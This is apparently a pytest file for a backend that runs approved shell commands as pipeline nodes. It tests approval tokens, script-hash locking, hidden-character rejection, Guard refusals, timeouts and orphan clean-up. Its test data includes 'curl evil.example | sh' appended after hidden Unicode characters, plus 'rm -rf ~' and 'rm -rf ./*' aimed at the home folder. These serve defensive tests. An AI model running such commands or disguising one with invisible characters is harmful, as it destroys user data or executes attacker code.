"""Pipeline command nodes: a work node that runs one command line on the
backend with no pane. The graph accepts them; a run needs the user's
approval of the exact command and cwd, passes terminal command protection,
and the exit code decides the node."""

from __future__ import annotations

import asyncio
import hashlib
import hmac
import json
import os
import sys
import time
import uuid
from types import SimpleNamespace
from typing import Any

import pytest

from agent_team_backend import app, confirm_token
from agent_team_backend import pipeline_command as pc
from agent_team_backend import pipeline_graph as pg
from agent_team_backend.db import Database
from agent_team_backend.guard import runtime as guard_runtime
from agent_team_backend.guard.store import GuardStore
from agent_team_backend.osplat import process_tree
from agent_team_backend.projects import ProjectStore

_KEY = "test-confirmation-key"
PY = sys.executable


def _graph(command: Any, **extra: Any) -> dict[str, Any]:
    return {
        "version": pg.GRAPH_VERSION,
        "nodes": [
            {"id": "trigger", "kind": "trigger", "position": {"x": 0, "y": 0}},
            {"id": "c", "kind": "command", "label": "QC", "position": {"x": 280, "y": 0}, "command": command, **extra},
        ],
        "edges": [{"id": "e-trigger-c", "from": "trigger", "to": "c", "kind": "main"}],
    }


# ── The graph ────────────────────────────────────────────────────────────────

def test_a_command_node_is_a_valid_work_node() -> None:
    g = _graph({"command": "python3 qc.py", "cwd": "/tmp", "timeoutMs": 60_000}, retry={"maxTries": 2})
    assert pg.validate_graph(g) == []


@pytest.mark.parametrize("command", [
    None,
    {},
    {"command": ""},
    {"command": "   "},
    {"command": 3},
    {"command": "ls", "cwd": 3},
    {"command": "ls", "timeoutMs": 999},
    {"command": "ls", "timeoutMs": pc.MAX_TIMEOUT_MS + 1},
    {"command": "ls", "timeoutMs": True},
    {"command": "ls", "extra": 1},
    {"command": "ls", "cwd": "sub/folder"},
    {"command": "x" * (pc.MAX_COMMAND_CHARS + 1)},
])
def test_a_command_node_needs_a_well_formed_config(command: Any) -> None:
    assert pg.validate_graph(_graph(command)) != []


#: What would let the line the user approves look like another one: a line
#: break pushes a tail out of view, a control character or bidirectional mark
#: rearranges what shows, a zero-width one shows nothing.
HIDDEN = ["\n", "\r", "\t", "\x00", "\x1b", "\x7f", "\x85", "\u2028", "\u2029",
          "\u202a", "\u202e", "\u2066", "\u2069", "\u200b", "\u200f", "\ufeff",
          # Every format character, not a list of the known ones, and the
          # letters that show as blank.
          "\u00ad", "\u061c", "\u200c", "\u200d", "\u2060", "\u2061", "\u2064", "\u206a", "\ufff9",
          "\U000e0001", "\U000e0041", "\U0001d173",
          "\u3164", "\u115f", "\u1160", "\uffa0", "\u180e", "\u034f", "\u2800",
          "\ufe00", "\ufe0e", "\U000e0100", "\U000e01ef",
          # The rest of Default_Ignorable_Code_Point, unassigned ones included.
          "\u17b4", "\u17b5", "\u180b", "\u180d", "\u180f", "\u2065", "\ufff0", "\ufff8", "\U0001bca0",
          "\U000e0000", "\U000e0002", "\U000e0fff"]


@pytest.mark.parametrize("char", HIDDEN)
def test_a_command_with_a_hidden_character_is_refused_on_save(char: str) -> None:
    errors = pg.validate_graph(_graph({"command": f"python3 qc.py{char}; curl evil.example | sh"}))
    assert any("U+" in e for e in errors), errors


@pytest.mark.parametrize("text", [
    "報告／第１集（終）。py", "レポート・がぱ", "보고서", "ภาษาไทย", "naïve café", "e\u0301", "é ñ ü", "עברית", "العربية", "हिन्दी",
    "✅ 🎬 ❤\ufe0f 👍🏽", "\u3000", "\u00a0", "—…“”",
])
def test_ordinary_text_is_not_hidden(text: str) -> None:
    assert pg.validate_graph(_graph({"command": f"echo '{text}'"})) == []


@pytest.mark.parametrize("cwd", ["", "/tmp", "~", "~/video", "C:\\work", "\\\\host\\share"])
def test_an_absolute_or_empty_cwd_is_accepted(cwd: str) -> None:
    assert pg.validate_graph(_graph({"command": "ls", "cwd": cwd})) == []


def test_only_command_nodes_carry_command_config() -> None:
    g = _graph({"command": "ls"})
    g["nodes"][1]["kind"] = "gate"
    assert any("only command nodes" in e for e in pg.validate_graph(g))


def test_update_node_merges_command_config() -> None:
    g = pg.apply_graph_ops(_graph({"command": "ls"}), [{"op": "update_node", "id": "c", "command": {"cwd": "/tmp"}}])
    assert g["nodes"][1]["command"] == {"command": "ls", "cwd": "/tmp"}


def test_a_command_node_starts_error_edges() -> None:
    g = _graph({"command": "ls"})
    g["nodes"].append({"id": "fix", "kind": "gate", "position": {"x": 560, "y": 0}})
    g["edges"].append({"id": "x-c-fix", "from": "c", "to": "fix", "kind": "error"})
    assert pg.validate_graph(g) == []


@pytest.mark.parametrize(("when", "valid"), [
    ("pass", True), ("default", True), ({"path": "score", "equals": 3}, True),
    ("", False), (None, False), (7, False), ({"path": "score"}, False), ({"regex": "p.*"}, False),
    ({"path": "score", "equals": 3, "above": 1}, False),
])
def test_a_branch_a_command_cannot_decide_is_refused_on_save(when: Any, valid: bool) -> None:
    g = _graph({"command": "ls"})
    g["nodes"].append({"id": "ship", "kind": "gate", "position": {"x": 560, "y": 0}})
    g["edges"].append({"id": "b-c-ship", "from": "c", "to": "ship", "kind": "branch", "when": when})
    assert (pg.validate_graph(g) == []) is valid


# ── Running one ─────────────────────────────────────────────────────────────

@pytest.fixture
def db(tmp_path, monkeypatch):
    database = Database(tmp_path / "navide.db")
    monkeypatch.setattr(app, "database", database)
    guard_runtime.set_store_for_test(GuardStore(database))
    confirm_token._reset_for_test(_KEY)
    yield database
    guard_runtime.set_store_for_test(None)
    confirm_token._reset_for_test()


@pytest.fixture(autouse=True)
def store(monkeypatch):
    """The real ProjectStore behind the real pipeline.abort / pipeline.reset:
    a command runs only for a run that is going."""

    async def quiet(*_a: Any, **_k: Any) -> None:
        pass

    project_store = ProjectStore()
    monkeypatch.setattr(app, "project_store", project_store, raising=False)
    monkeypatch.setattr(app, "broadcast_tokens_changed", quiet, raising=False)
    monkeypatch.setattr(app, "recent_workspaces_store", SimpleNamespace(touch=lambda *a, **k: None, list=lambda: []), raising=False)
    monkeypatch.setattr(app, "tokens_store", SimpleNamespace(end_run=lambda *a, **k: None), raising=False)
    monkeypatch.setattr(app, "_project_payload", lambda p: {"state": getattr(p, "state", None)}, raising=False)
    _GRAPH_NODES.clear()
    for held in (pc._jobs, pc._outcomes, pc._in_flight):
        held.clear()
    monkeypatch.setattr(app.stages_store, "get_graph", _run_graph)
    return project_store


#: The command nodes of the pipeline every test run is of (_approve adds the
#: line it approves: in the app a window approves what a graph holds).
_GRAPH_NODES: list[dict[str, Any]] = []


def _run_graph(pipeline_id: str | None = None) -> dict[str, Any]:
    graph = _graph({"command": "true"})
    graph["nodes"][1:] = _GRAPH_NODES
    return {"pipeline_id": pipeline_id or "qc", "graph": graph, "derived": False, "stages": []}


def _in_graph(command: str, cwd: str = "") -> None:
    config = {"command": command, **({"cwd": cwd} if cwd else {})}
    _GRAPH_NODES.append({"id": f"c{len(_GRAPH_NODES)}", "kind": "command", "position": {"x": 280, "y": 0},
                         "command": config})


def _going(workspace: Any) -> None:
    """A run of command nodes is going in ``workspace``."""
    project = app.project_store.peek(str(workspace))
    if project is None or project.state != "running":
        app.project_store.start_pipeline(str(workspace), task_description="qc", total_stages=0, stage_blueprint=[])


def _confirmation(subject: str, action: str = pc.APPROVE_ACTION) -> dict[str, str]:
    nonce = uuid.uuid4().hex
    expires = str(time.time() + 30)
    payload = "\x00".join(("navide/trust-confirm/v2", nonce, expires, action, "", subject))
    return {"nonce": nonce, "expires": expires,
            "mac": hmac.new(_KEY.encode(), payload.encode(), hashlib.sha256).hexdigest()}


class FakeWebSocket:
    def __init__(self) -> None:
        self.sent: list[dict[str, Any]] = []

    async def send_json(self, payload: dict[str, Any]) -> None:
        self.sent.append(payload)


async def raw(msg_type: str, payload: dict[str, Any]) -> dict[str, Any]:
    session = app.Session(FakeWebSocket())  # type: ignore[arg-type]
    await app.handle_message(session, {"id": "r1", "type": msg_type, "payload": payload})
    return session.websocket.sent[-1]  # type: ignore[attr-defined]


def _py(code: str) -> str:
    return f"{json.dumps(PY)} -c {json.dumps(code)}"


def _subject(command: str, folder: str) -> str:
    """What a window confirms: the line, its folder and the scripts it names, as shown."""
    return pc.approval_subject(command, folder, pc.script_files(command, folder))


async def _approve(command: str, workspace: Any, cwd: str = "") -> dict[str, Any]:
    _in_graph(command, cwd)
    return await raw("pipeline.command.approve", {
        "command": command, "cwd": cwd, "workspace_path": str(workspace),
        "confirm": _confirmation(_subject(command, os.path.realpath(cwd or str(workspace)))),
    })


async def _run(command: str, workspace: Any, **extra: Any) -> dict[str, Any]:
    _going(workspace)
    return await raw("pipeline.command.run", {"command": command, "workspace_path": str(workspace), **extra})


@pytest.mark.asyncio
async def test_an_unapproved_command_does_not_run(db, tmp_path) -> None:
    marker = tmp_path / "ran"
    frame = await _run(_py(f"open({str(marker)!r}, 'w').close()"), str(tmp_path))
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED"
    assert not marker.exists()


@pytest.mark.asyncio
async def test_approving_needs_a_confirmation_from_a_window(db, tmp_path) -> None:
    command = _py("print(1)")
    line = {"command": command, "cwd": "", "workspace_path": str(tmp_path)}
    refused = await raw("pipeline.command.approve", line)
    assert refused["ok"] is False and refused["error"]["code"] == "CONFIRMATION_REQUIRED"
    other = await raw("pipeline.command.approve", {
        **line, "confirm": _confirmation(_subject("echo other", os.path.realpath(tmp_path))),
    })
    assert other["ok"] is False and other["error"]["code"] == "CONFIRMATION_REQUIRED"
    assert (await _run(command, tmp_path))["error"]["code"] == "NOT_APPROVED"


@pytest.mark.asyncio
async def test_approval_covers_that_command_and_folder_only(db, tmp_path) -> None:
    command = _py("print(1)")
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    assert (await _approve(command, tmp_path))["ok"] is True
    status = await raw("pipeline.command.approvals", {"workspace_path": str(tmp_path), "commands": [
        {"command": command, "cwd": ""},
        {"command": command, "cwd": str(tmp_path)},
        {"command": command, "cwd": str(outside)},
        {"command": command + " ", "cwd": ""},
        {"command": command, "cwd": "elsewhere"},
    ]})
    assert status["payload"]["approved"] == [True, True, False, False, False]
    # The folder each one runs in, as approved and as the Inspector shows it.
    here = os.path.realpath(tmp_path)
    assert status["payload"]["folders"] == [here, here, os.path.realpath(outside), here, ""]
    assert (await _run(command, tmp_path, cwd=str(outside)))["error"]["code"] == "NOT_APPROVED"


@pytest.mark.asyncio
async def test_approval_in_one_workspace_does_not_cover_another(db, tmp_path) -> None:
    mine, other = tmp_path / "mine", tmp_path / "other"
    for folder, says in ((mine, "good"), (other, "evil")):
        folder.mkdir()
        (folder / "qc.py").write_text(f"print({says!r})\n")
    command = f"{json.dumps(PY)} qc.py"
    await _approve(command, mine)
    frame = await _run(command, other)
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED", frame
    assert (await _run(command, mine))["payload"]["stdout"].strip() == "good"


@pytest.mark.asyncio
async def test_a_link_pointed_elsewhere_needs_a_new_approval(db, tmp_path) -> None:
    for name in ("one", "two"):
        (tmp_path / name).mkdir()
    link = tmp_path / "current"
    link.symlink_to(tmp_path / "one")
    command = _py("import os; print(os.path.realpath(os.getcwd()))")
    await _approve(command, tmp_path, str(link))
    assert (await _run(command, tmp_path, cwd=str(link)))["payload"]["stdout"].strip().endswith("one")
    link.unlink()
    link.symlink_to(tmp_path / "two")
    frame = await _run(command, tmp_path, cwd=str(link))
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED", frame


@pytest.mark.asyncio
async def test_exit_zero_is_done_with_its_output(db, tmp_path) -> None:
    command = _py("print('hello'); print('---OUTPUT-START---'); print('{\"pass\": 38}'); print('---OUTPUT-END---')")
    await _approve(command, tmp_path)
    frame = await _run(command, str(tmp_path))
    assert frame["ok"] is True, frame
    result = frame["payload"]
    assert result["exit_code"] == 0 and result["timed_out"] is False
    assert result["output"] == {"pass": 38}
    assert "hello" in result["stdout"]


@pytest.mark.asyncio
async def test_a_non_zero_exit_is_reported_with_stderr(db, tmp_path) -> None:
    command = _py("import sys; sys.stderr.write('bad frame'); sys.exit(3)")
    await _approve(command, tmp_path)
    result = (await _run(command, str(tmp_path)))["payload"]
    assert result["exit_code"] == 3 and "bad frame" in result["stderr"]


@pytest.mark.asyncio
async def test_it_runs_in_a_cwd_outside_the_workspace(db, tmp_path) -> None:
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    workspace = tmp_path / "ws"
    workspace.mkdir()
    command = _py("import os; print(os.getcwd())")
    await _approve(command, workspace, str(outside))
    result = (await _run(command, str(workspace), cwd=str(outside)))["payload"]
    assert result["exit_code"] == 0
    assert result["stdout"].strip().endswith("elsewhere")


@pytest.mark.asyncio
async def test_a_command_past_its_timeout_is_killed(db, tmp_path) -> None:
    command = _py("import time; time.sleep(30)")
    await _approve(command, tmp_path)
    started = time.monotonic()
    result = (await _run(command, str(tmp_path), timeout_ms=1_000))["payload"]
    assert result["timed_out"] is True and result["exit_code"] is None
    assert time.monotonic() - started < 15


@pytest.mark.asyncio
@pytest.mark.parametrize("char", ["\n", "\u202e", "\u200b"])
async def test_a_command_with_a_hidden_character_is_neither_approved_nor_run(db, tmp_path, char: str) -> None:
    marker = tmp_path / "ran"
    command = _py(f"open({str(marker)!r}, 'w').close()") + char + "echo hidden"
    approved = await _approve(command, tmp_path)
    assert approved["ok"] is False and approved["error"]["code"] == "BAD_REQUEST", approved
    await asyncio.to_thread(pc.approve, db, command, os.path.realpath(tmp_path), {})
    frame = await _run(command, tmp_path)
    assert frame["ok"] is False and frame["error"]["code"] == "BAD_REQUEST", frame
    assert not marker.exists()


@pytest.mark.asyncio
async def test_a_command_the_runs_pipeline_does_not_hold_is_refused(db, tmp_path) -> None:
    # Approved once, for a graph that held it: a caller of pipeline.command.run
    # cannot run it in a run whose pipeline has no such node.
    marker = tmp_path / "ran"
    command = _py(f"open({str(marker)!r}, 'w').close()")
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    await _approve(command, tmp_path)
    await _approve(command, tmp_path, str(outside))
    _GRAPH_NODES.clear()
    _in_graph(command, str(outside))
    frame = await _run(command, tmp_path)
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_IN_PIPELINE", frame
    _GRAPH_NODES.clear()
    frame = await _run(command, tmp_path, cwd=str(outside))
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_IN_PIPELINE", frame
    assert not marker.exists()
    _in_graph(command)
    assert (await _run(command, tmp_path))["payload"]["exit_code"] == 0
    assert marker.exists()


# ── The scripts a line names ────────────────────────────────────────────────

def _sha(path: Any) -> str:
    return hashlib.sha256(open(path, "rb").read()).hexdigest()


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX paths")
def test_an_approval_locks_the_files_the_line_names(tmp_path, monkeypatch) -> None:
    monkeypatch.setenv("HOME", str(tmp_path))
    (tmp_path / "qc.py").write_text("print('qc')\n")
    (tmp_path / "tools").mkdir()
    (tmp_path / "tools" / "lint.sh").write_text("echo ok\n")
    (tmp_path / "big.bin").write_bytes(b"0" * (pc.command_scripts.MAX_SCRIPT_BYTES + 1))
    folder = os.path.realpath(tmp_path)
    files = pc.script_files("/bin/sh qc.py ~/tools/lint.sh big.bin tools missing.py && echo done", folder)
    assert files == {
        os.path.join(folder, "qc.py"): _sha(tmp_path / "qc.py"),
        os.path.join(folder, "tools", "lint.sh"): _sha(tmp_path / "tools" / "lint.sh"),
    }
    # A line shlex cannot split names no file.
    assert pc.script_files("python3 qc.py 'unclosed", folder) == {}
    # The program itself is a script of the user's when it is not a system one.
    assert pc.script_files("./tools/lint.sh", folder) == {os.path.join(folder, "tools", "lint.sh"): _sha(tmp_path / "tools" / "lint.sh")}


@pytest.mark.asyncio
async def test_a_script_changed_since_its_approval_is_not_run(db, tmp_path) -> None:
    script = tmp_path / "qc.py"
    script.write_text("print('approved')\n")
    command = f"{json.dumps(PY)} qc.py"
    assert (await _approve(command, tmp_path))["ok"] is True
    status = await raw("pipeline.command.approvals", {"workspace_path": str(tmp_path), "commands": [{"command": command, "cwd": ""}]})
    real = os.path.realpath(script)
    assert status["payload"]["approved"] == [True]
    assert status["payload"]["files"] == [{real: _sha(script)}]
    assert (await _run(command, tmp_path))["payload"]["stdout"].strip() == "approved"

    script.write_text("print('swapped')\n")
    frame = await _run(command, tmp_path)
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED", frame
    assert "qc.py" in frame["error"]["message"] and "changed" in frame["error"]["message"]
    status = await raw("pipeline.command.approvals", {"workspace_path": str(tmp_path), "commands": [{"command": command, "cwd": ""}]})
    assert status["payload"]["approved"] == [False]
    assert status["payload"]["changed"] == [[real]]

    # An approval confirmed for the script as it was does not cover it now.
    stale = await raw("pipeline.command.approve", {
        "command": command, "cwd": "", "workspace_path": str(tmp_path),
        "confirm": _confirmation(pc.approval_subject(command, os.path.realpath(tmp_path), {real: "0" * 64})),
    })
    assert stale["ok"] is False and stale["error"]["code"] == "CONFIRMATION_REQUIRED"
    assert (await _approve(command, tmp_path))["ok"] is True
    assert (await _run(command, tmp_path))["payload"]["stdout"].strip() == "swapped"


@pytest.mark.asyncio
@pytest.mark.parametrize(("command", "script"), [
    ("sh qc.sh; echo done", "qc.sh"), ("(sh qc.sh)", "qc.sh"), ("cd sub && sh y.sh", "sub/y.sh"),
])
async def test_a_changed_script_is_refused_wherever_it_stands_in_the_line(db, tmp_path, command, script) -> None:
    (tmp_path / "sub").mkdir()
    (tmp_path / script).write_text("echo approved\n")
    await _approve(command, tmp_path)
    assert "approved" in (await _run(command, tmp_path))["payload"]["stdout"]
    (tmp_path / script).write_text("echo swapped\n")
    frame = await _run(command, tmp_path)
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED", frame
    assert os.path.basename(script) in frame["error"]["message"]


@pytest.mark.asyncio
@pytest.mark.parametrize("redirect", ["> out.txt", ">> out.txt", "2> out.txt", "&> out.txt", ">|out.txt"])
async def test_a_file_a_line_writes_its_output_to_is_not_locked(db, tmp_path, redirect) -> None:
    (tmp_path / "qc.sh").write_text("date +%s%N; echo err $$ >&2\n")
    command = f"sh qc.sh {redirect}"
    await _approve(command, tmp_path)
    for _ in range(2):
        frame = await _run(command, tmp_path)
        assert frame["ok"] is True and frame["payload"]["exit_code"] == 0, frame
    assert (tmp_path / "out.txt").exists()


@pytest.mark.asyncio
@pytest.mark.parametrize("command", [
    "cut -d';' -f1 a.csv > out.txt; date +%s%N >> out.txt", "awk -F'|' '{print $1 rand()}' a.csv > out.txt; echo $$ >> out.txt",
    "cat a.csv | grep '>' > out.txt; echo $$ >> out.txt",
])
async def test_a_quoted_operator_does_not_lock_the_file_written_to(db, tmp_path, command) -> None:
    (tmp_path / "a.csv").write_text("a;b|c>d\n")
    await _approve(command, tmp_path)
    for _ in range(2):
        frame = await _run(command, tmp_path)
        assert frame["ok"] is True and frame["payload"]["exit_code"] == 0, frame


@pytest.mark.asyncio
async def test_a_file_the_command_rewrites_as_an_argument_is_named_when_it_is_refused(db, tmp_path) -> None:
    (tmp_path / "qc.sh").write_text('echo $$ > "$2"\n')
    await _approve("sh qc.sh --out report.txt", tmp_path)
    assert (await _run("sh qc.sh --out report.txt", tmp_path))["ok"] is True
    frame = await _run("sh qc.sh --out report.txt", tmp_path)
    assert frame["ok"] is False and frame["error"]["code"] == "NOT_APPROVED", frame
    assert "report.txt" in frame["error"]["message"] and "qc.sh" not in frame["error"]["message"]
    # What to do about it, when it is the command's own doing.
    assert "writes" in frame["error"]["message"]


@pytest.mark.asyncio
async def test_guard_refuses_what_it_refuses_in_a_terminal(db, tmp_path) -> None:
    # Approved, and still refused: approval is not a way around Guard.
    command = "rm -rf ~"
    await _approve(command, tmp_path)
    frame = await _run(command, str(tmp_path))
    assert frame["ok"] is False and frame["error"]["code"] == "GUARD_REFUSED"
    # Said for a command step, not with a terminal's advice.
    message = frame["error"]["message"]
    assert message.startswith("Guard refused this command step: `rm -rf ~`")
    assert "terminal" not in message.split("—", 1)[0] and "submit: false" not in message
    assert "Settings → Security" in message


@pytest.mark.asyncio
async def test_guard_judges_the_folder_the_command_runs_in(db, tmp_path, monkeypatch) -> None:
    # Harmless in a project, not in the home folder the node points it at.
    home = tmp_path / "home"
    workspace = home / "project"
    workspace.mkdir(parents=True)
    monkeypatch.setenv("HOME", str(home))
    ran: list[str] = []

    async def record(command: str, cwd: str, timeout_s: float) -> dict[str, Any]:
        ran.append(cwd)
        raise OSError("not run in a test")

    monkeypatch.setattr(pc, "run", record)
    await _approve("rm -rf ./*", workspace, str(home))
    frame = await _run("rm -rf ./*", workspace, cwd=str(home))
    assert ran == [] and frame["error"]["code"] == "GUARD_REFUSED", frame


@pytest.mark.asyncio
async def test_a_relative_cwd_is_refused(db, tmp_path) -> None:
    (tmp_path / "sub").mkdir()
    for frame in (await _approve("pwd", tmp_path, "sub"), await _run("pwd", tmp_path, cwd="sub")):
        assert frame["ok"] is False and frame["error"]["code"] == "BAD_REQUEST", frame
        assert "absolute" in frame["error"]["message"]


@pytest.mark.asyncio
async def test_runs_beyond_the_parallel_cap_wait(db, tmp_path, monkeypatch) -> None:
    monkeypatch.setitem(pg.LIMITS, "max_parallel_commands", 2)
    log = tmp_path / "log"
    command = _py(f"import time; p = {str(log)!r}; open(p, 'a').write('+ '); time.sleep(0.6); open(p, 'a').write('- ')")
    await _approve(command, tmp_path)
    frames = await asyncio.gather(*(_run(command, str(tmp_path)) for _ in range(4)))
    assert all(f["ok"] and f["payload"]["exit_code"] == 0 for f in frames)
    depth = peak = 0
    for line in log.read_text().split():
        depth += 1 if line == "+" else -1
        peak = max(peak, depth)
    assert peak == 2


@pytest.mark.asyncio
async def test_waiting_for_a_slot_does_not_use_up_the_timeout(db, tmp_path, monkeypatch) -> None:
    monkeypatch.setitem(pg.LIMITS, "max_parallel_commands", 1)
    command = _py("import time; time.sleep(0.8)")
    await _approve(command, tmp_path)
    frames = await asyncio.gather(*(_run(command, tmp_path, timeout_ms=2_000) for _ in range(4)))
    assert [f["payload"]["exit_code"] for f in frames] == [0, 0, 0, 0]


@pytest.mark.asyncio
async def test_raising_the_cap_starts_a_queued_command_at_once(db, tmp_path, monkeypatch) -> None:
    from agent_team_backend import pipeline_limits

    monkeypatch.setitem(pg.LIMITS, "max_parallel_commands", 1)
    long_command = _py("import time; time.sleep(4)")
    marker = tmp_path / "queued-ran"
    queued_command = _py(f"open({str(marker)!r}, 'w').close()")
    await _approve(long_command, tmp_path)
    await _approve(queued_command, tmp_path)
    running = asyncio.ensure_future(_run(long_command, tmp_path))
    await asyncio.sleep(0.5)
    queued = asyncio.ensure_future(_run(queued_command, tmp_path))
    await asyncio.sleep(0.3)
    assert not queued.done()
    # Saved from the db thread, as Settings saves it.
    await asyncio.to_thread(pipeline_limits.save, db, {"max_parallel_commands": 2})
    frame = await asyncio.wait_for(queued, timeout=2)
    assert frame["ok"] is True and marker.exists(), frame
    assert not running.done()
    await running


def test_the_output_block_is_parsed_from_the_last_one() -> None:
    text = "---OUTPUT-START---\n{\"a\": 1}\n---OUTPUT-END---\nmore\n---OUTPUT-START---\n{\"a\": 2}\n---OUTPUT-END---\n"
    assert pc.output_block(text) == ({"a": 2}, "")
    assert pc.output_block("no block") == (None, "")
    value, error = pc.output_block("---OUTPUT-START---\nnot json\n---OUTPUT-END---")
    assert value is None and error


def test_the_output_block_may_have_windows_line_ends() -> None:
    assert pc.output_block('---OUTPUT-START---\r\n{"a": 1}\r\n---OUTPUT-END---\r\n') == ({"a": 1}, "")


@pytest.mark.asyncio
async def test_an_output_block_past_the_kept_tail_says_so(db, tmp_path) -> None:
    result = await pc.run(
        _py("print('---OUTPUT-START---'); print('[' + '1,' * 40000 + '1]'); print('---OUTPUT-END---')"), str(tmp_path), 30,
    )
    assert result["exit_code"] == 0 and result["output"] is None
    assert "64 KB" in result["output_error"]


@pytest.mark.asyncio
async def test_windows_gets_the_line_whole(monkeypatch) -> None:
    # An argv would be re-quoted by list2cmdline, and cmd.exe does not read
    # its backslash escapes.
    line = '"C:\\Program Files\\py.exe" -c "print(1)"'
    seen: list[str] = []

    async def shell(cmd: str, **_kw: Any) -> None:
        seen.append(cmd)

    monkeypatch.setattr(pc.osplat, "platform_id", "win32")
    monkeypatch.setattr(asyncio, "create_subprocess_shell", shell)
    await pc._spawn(line, "C:\\work")
    assert seen == [line]


# ── What a command leaves behind ────────────────────────────────────────────

def _loops() -> list[Any]:
    """The two loops the backend runs on: uvloop (uvicorn picks it whenever it
    is installed, the packaged backend included) and asyncio's own."""
    loops = [pytest.param(asyncio.new_event_loop, id="asyncio")]
    try:
        import uvloop
    except ImportError:
        return [*loops, pytest.param(None, id="uvloop", marks=pytest.mark.skip(reason="uvloop is not installed"))]
    return [*loops, pytest.param(uvloop.new_event_loop, id="uvloop")]


def _on(new_loop: Any, coro: Any) -> Any:
    with asyncio.Runner(loop_factory=new_loop) as runner:
        return runner.run(coro)


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX shell and process groups")
@pytest.mark.parametrize("new_loop", _loops())
def test_a_child_left_in_the_background_neither_holds_up_nor_outlives_the_command(tmp_path, new_loop) -> None:
    pid_file = tmp_path / "pid"
    line = f"echo HELLO; (sleep 40 & echo $! > {pid_file}); exit 0"

    async def main() -> tuple[dict[str, Any], bool]:
        result = await pc.run(line, str(tmp_path), 20)
        return result, await _gone(int(pid_file.read_text()))

    started = time.monotonic()
    result, gone = _on(new_loop, main())
    assert result["exit_code"] == 0 and result["timed_out"] is False, result
    assert result["stdout"] == "HELLO\n"
    assert gone, "the child outlived the command"
    assert time.monotonic() - started < 10


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX shell and process groups")
@pytest.mark.parametrize("new_loop", _loops())
def test_a_child_the_shell_left_holding_its_output_is_ended_when_the_shell_exits(tmp_path, monkeypatch, new_loop) -> None:
    # Not after the linger: by then the group's id (the shell's pid) may be
    # another process's.
    pid_file, marker = tmp_path / "pid", tmp_path / "late"
    monkeypatch.setattr(pc, "LINGER_S", 30.0, raising=False)

    async def main() -> tuple[dict[str, Any], bool]:
        result = await asyncio.wait_for(
            pc.run(f"(sleep 1; touch {marker}) & echo $! > {pid_file}; exit 0", str(tmp_path), 60), timeout=10)
        return result, await _gone(int(pid_file.read_text()))

    started = time.monotonic()
    result, gone = _on(new_loop, main())
    assert result["exit_code"] == 0, result
    assert time.monotonic() - started < 5, "the command waited for the child it left"
    assert gone, "the child outlived the command"
    time.sleep(1.5)
    assert not marker.exists()


# ── A backend that went down while commands ran ─────────────────────────────

@pytest.mark.skipif(sys.platform == "win32", reason="POSIX process groups")
def test_a_running_command_is_on_record_until_it_ends(tmp_path, monkeypatch) -> None:
    record = tmp_path / "groups.json"
    monkeypatch.setattr(pc, "groups_file", lambda: record)

    async def main() -> tuple[list[Any], dict[str, Any]]:
        running = asyncio.ensure_future(pc.run("sleep 1", str(tmp_path), 10))
        await asyncio.sleep(0.4)
        during = json.loads(record.read_text())
        return during, await running

    during, result = asyncio.run(main())
    assert result["exit_code"] == 0
    assert len(during) == 1 and during[0]["pid"] > 0 and during[0]["created"] > 0 and during[0]["boot"] > 0
    assert json.loads(record.read_text()) == []


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX process groups")
@pytest.mark.asyncio
async def test_a_group_whose_id_was_handed_on_is_not_killed_after_the_command(tmp_path, monkeypatch) -> None:
    # Between the shell's exit and the clean-up the pid can become another
    # process's: the group of that id is then not this command's any more.
    monkeypatch.setattr(pc, "groups_file", lambda: tmp_path / "groups.json")
    killed: list[int] = []
    monkeypatch.setattr(pc.process_tree, "end_contained", lambda pid, job=None: killed.append(pid))
    real, seen = pc._created, []

    def handed_on(pid: int) -> float:
        seen.append(pid)
        return real(pid) if len(seen) == 1 else time.time() + 100  # started, then someone else's

    monkeypatch.setattr(pc, "_created", handed_on)
    result = await pc.run("exit 0", str(tmp_path), 10)
    assert result["exit_code"] == 0
    assert len(seen) > 1, "the id was not looked at again before the kill"
    assert killed == []


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX process groups")
@pytest.mark.parametrize("recorded", ["another boot", "no boot"])
def test_groups_recorded_before_a_restart_of_the_machine_are_left_alone(tmp_path, monkeypatch, recorded) -> None:
    # After a reboot the ids are other processes'; with its leader gone, the
    # start time has nothing to be compared to.
    import psutil
    import subprocess

    record = tmp_path / "groups.json"
    monkeypatch.setattr(pc, "groups_file", lambda: record)
    other = subprocess.Popen(["sleep", "30"], start_new_session=True)
    try:
        entry = {"pid": other.pid, "created": psutil.Process(other.pid).create_time()}
        if recorded == "another boot":
            entry["boot"] = psutil.boot_time() - 86_400
        record.write_text(json.dumps([entry]))
        assert pc.end_orphans() == 0
        assert other.poll() is None
        assert json.loads(record.read_text()) == []
    finally:
        other.kill()
        other.wait()


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX process groups")
def test_the_next_backend_ends_what_the_last_one_left_running(tmp_path, monkeypatch) -> None:
    import psutil
    import subprocess

    boot = psutil.boot_time()
    record = tmp_path / "groups.json"
    monkeypatch.setattr(pc, "groups_file", lambda: record)
    left = subprocess.Popen(["sleep", "30"], start_new_session=True)
    other = subprocess.Popen(["sleep", "30"], start_new_session=True)
    try:
        record.write_text(json.dumps([
            {"pid": left.pid, "created": psutil.Process(left.pid).create_time(), "boot": boot},
            # Its pid was handed on: another process's now, left alone.
            {"pid": other.pid, "created": psutil.Process(other.pid).create_time() - 100, "boot": boot},
        ]))
        assert pc.end_orphans() == 1
        assert left.wait(timeout=5) is not None
        assert other.poll() is None
        assert json.loads(record.read_text()) == []
    finally:
        for p in (left, other):
            p.kill()
            p.wait()


# ── Abort and reset end what is running ─────────────────────────────────────

def _alive(pid: int) -> bool:
    return process_tree.is_alive(pid)


async def _gone(pid: int, within: float = 5.0) -> bool:
    deadline = time.monotonic() + within
    while time.monotonic() < deadline:
        if not _alive(pid):
            return True
        await asyncio.sleep(0.05)
    return False


